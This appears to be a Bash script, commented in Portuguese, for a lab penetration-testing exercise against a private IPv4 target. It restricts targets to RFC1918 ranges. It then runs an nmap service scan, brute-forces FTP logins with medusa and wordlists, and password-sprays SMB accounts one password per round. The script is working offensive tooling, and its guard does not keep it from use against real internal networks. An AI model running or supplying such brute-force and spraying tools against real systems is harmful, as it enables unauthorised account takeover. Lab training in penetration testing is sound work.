#!/usr/bin/env bash
# Auditoria educacional restrita a IPv4 privado RFC1918 em laboratório Host-Only.
# Uso: ./scripts/enum_and_audit.sh <IP_PRIVADO_DO_ALVO>
set -Eeuo pipefail

SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
ROOT="$(cd -- "${SCRIPT_DIR}/.." && pwd)"
USERS="${ROOT}/wordlists/users.txt"
PASSWORDS="${ROOT}/wordlists/passwords.txt"
TARGET="${1:-}"

die(){ printf '[ERRO] %s\n' "$*" >&2; exit 1; }
[[ -n "$TARGET" ]] || die "Informe o IPv4 privado do alvo."
[[ -r "$USERS" && -r "$PASSWORDS" ]] || die "Wordlists ausentes ou sem leitura."
for bin in nmap medusa python3; do command -v "$bin" >/dev/null 2>&1 || die "$bin não encontrado."; done

python3 - "$TARGET" <<'PY'
import ipaddress,sys
try: ip=ipaddress.ip_address(sys.argv[1])
except ValueError: raise SystemExit("Alvo inválido: informe IPv4.")
nets=("10.0.0.0/8","172.16.0.0/12","192.168.0.0/16")
if ip.version != 4 or not any(ip in ipaddress.ip_network(n) for n in nets):
    raise SystemExit("Alvo recusado: use somente IPv4 privado RFC1918 do laboratório.")
PY

printf '[*] Reconhecimento Nmap em %s\n' "$TARGET"
nmap -sV -p 21,80,139,445 "$TARGET"

printf '[*] Auditoria FTP controlada\n'
medusa -h "$TARGET" -U "$USERS" -P "$PASSWORDS" -M ftp -t 4

TMP="$(mktemp)"
trap 'rm -f "$TMP"' EXIT
printf '[*] Password spraying SMB: uma senha por rodada\n'
while IFS= read -r password || [[ -n "$password" ]]; do
  [[ -n "${password//[[:space:]]/}" ]] || continue
  printf '%s\n' "$password" > "$TMP"
  medusa -h "$TARGET" -U "$USERS" -P "$TMP" -M smbnt -t 4
done < "$PASSWORDS"
printf '[*] Auditoria concluída. Revise logs e valide resultados manualmente.\n'
